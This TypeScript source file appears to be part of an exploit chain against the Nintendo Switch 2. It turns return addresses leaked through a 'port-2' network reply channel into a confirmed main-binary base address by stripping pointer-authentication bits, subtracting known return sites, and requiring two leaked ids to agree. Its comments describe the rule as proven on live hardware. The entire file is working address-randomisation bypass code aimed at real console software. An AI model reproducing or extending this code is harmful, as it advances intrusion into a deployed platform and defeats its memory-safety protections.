/**
 * The live-proven way to read a `main_base` out of the port-2 leak.
 *
 * `leak.ts` holds a stricter, Switch-1-era oracle: it insists the same reply
 * group also disclose a saved x29 ending in 0xf0, and that the base sit in
 * 0x600000000000..0x800000000000. Neither holds on the console. The live rule
 * is this one:
 *
 *   subtract each known return site from each leaked id (after masking off the
 *   PAC signature), keep the differences that are page-aligned, and call a base
 *   confirmed once two leaked ids agree on it.
 *
 * No x29, no base range. `leak.ts` stays as it is because the offline vectors
 * pin it; this is what the hardware path calls.
 */

import { LEAK_RETURN_SITES } from '../violet/index.ts';
import type { Type9Entry } from './leak.ts';

/**
 * Switch 2 signs stack return addresses with PAC in bits 63:39, so a leaked x30
 * carries a signature we have to drop before it means anything.
 * (`leak_port2.py`'s `PAC_MASK`.)
 */
export const PAC_MASK = 0x7f_ffff_ffffn;

export interface BaseCandidate {
  /** The leaked id this came from, exactly as the console sent it. */
  readonly id: bigint;
  /** The return site subtracted. */
  readonly site: number;
  readonly label: string;
  readonly base: bigint;
  /** True when the id had PAC bits set, so masking changed it. */
  readonly pacApplied: boolean;
}

export interface ConfirmedBase {
  /** The base, or null when nothing page-aligned came back. */
  readonly mainBase: bigint | null;
  /** True only when two or more leaked ids agree on `mainBase`. */
  readonly confirmed: boolean;
  /** Every page-aligned candidate, for the trace file. */
  readonly candidates: readonly BaseCandidate[];
  /** How many distinct ids backed `mainBase`. */
  readonly agreeing: number;
  /** Page-aligned bases that disagree with each other, if any. */
  readonly rivals: readonly bigint[];
}

/**
 * Applies `leak_port2.py`'s `summarize_replies` base rule to decoded type-9
 * replies. Entries the console never stores (tag 0xfd) carry nothing, and the
 * same reply arriving twice through a reliable retransmit must not count as two
 * witnesses, so ids are deduplicated before they vote.
 */
export function confirmMainBase(entries: readonly Type9Entry[]): ConfirmedBase {
  const seen = new Set<string>();
  const candidates: BaseCandidate[] = [];

  for (const entry of entries) {
    if (entry.tag === 0xfd) continue;
    const dedupe = `${entry.key}:${entry.tag}:${entry.id}`;
    if (seen.has(dedupe)) continue;
    seen.add(dedupe);

    const masked = entry.id & PAC_MASK;
    for (const { offset, label } of LEAK_RETURN_SITES) {
      const base = masked - BigInt(offset);
      if (base < 0n || (base & 0xfffn) !== 0n) continue;
      candidates.push({ id: entry.id, site: offset, label, base, pacApplied: masked !== entry.id });
    }
  }

  // One id can match several sites; each id votes once per base it supports.
  const voters = new Map<bigint, Set<bigint>>();
  for (const c of candidates) {
    const set = voters.get(c.base) ?? new Set<bigint>();
    set.add(c.id);
    voters.set(c.base, set);
  }

  const bases = [...voters.entries()].sort((a, b) => b[1].size - a[1].size || (a[0] < b[0] ? -1 : 1));
  if (bases.length === 0) return { mainBase: null, confirmed: false, candidates, agreeing: 0, rivals: [] };

  const [best, backers] = bases[0]!;
  const rivals = bases.slice(1).map(([base]) => base);

  // Python confirms on a clear winner. Two bases with two witnesses each means
  // something is wrong with the capture, not that the first one wins.
  const tied = bases.length > 1 && bases[1]![1].size === backers.size;
  if (backers.size >= 2 && !tied) {
    return { mainBase: best, confirmed: true, candidates, agreeing: backers.size, rivals };
  }
  // A single page-aligned candidate is reported but not confirmed, matching
  // Python's `len(aligned4k_bases) == 1` branch; the caller decides.
  if (bases.length === 1) {
    return { mainBase: best, confirmed: false, candidates, agreeing: backers.size, rivals };
  }
  return { mainBase: null, confirmed: false, candidates, agreeing: 0, rivals: bases.map(([b]) => b) };
}
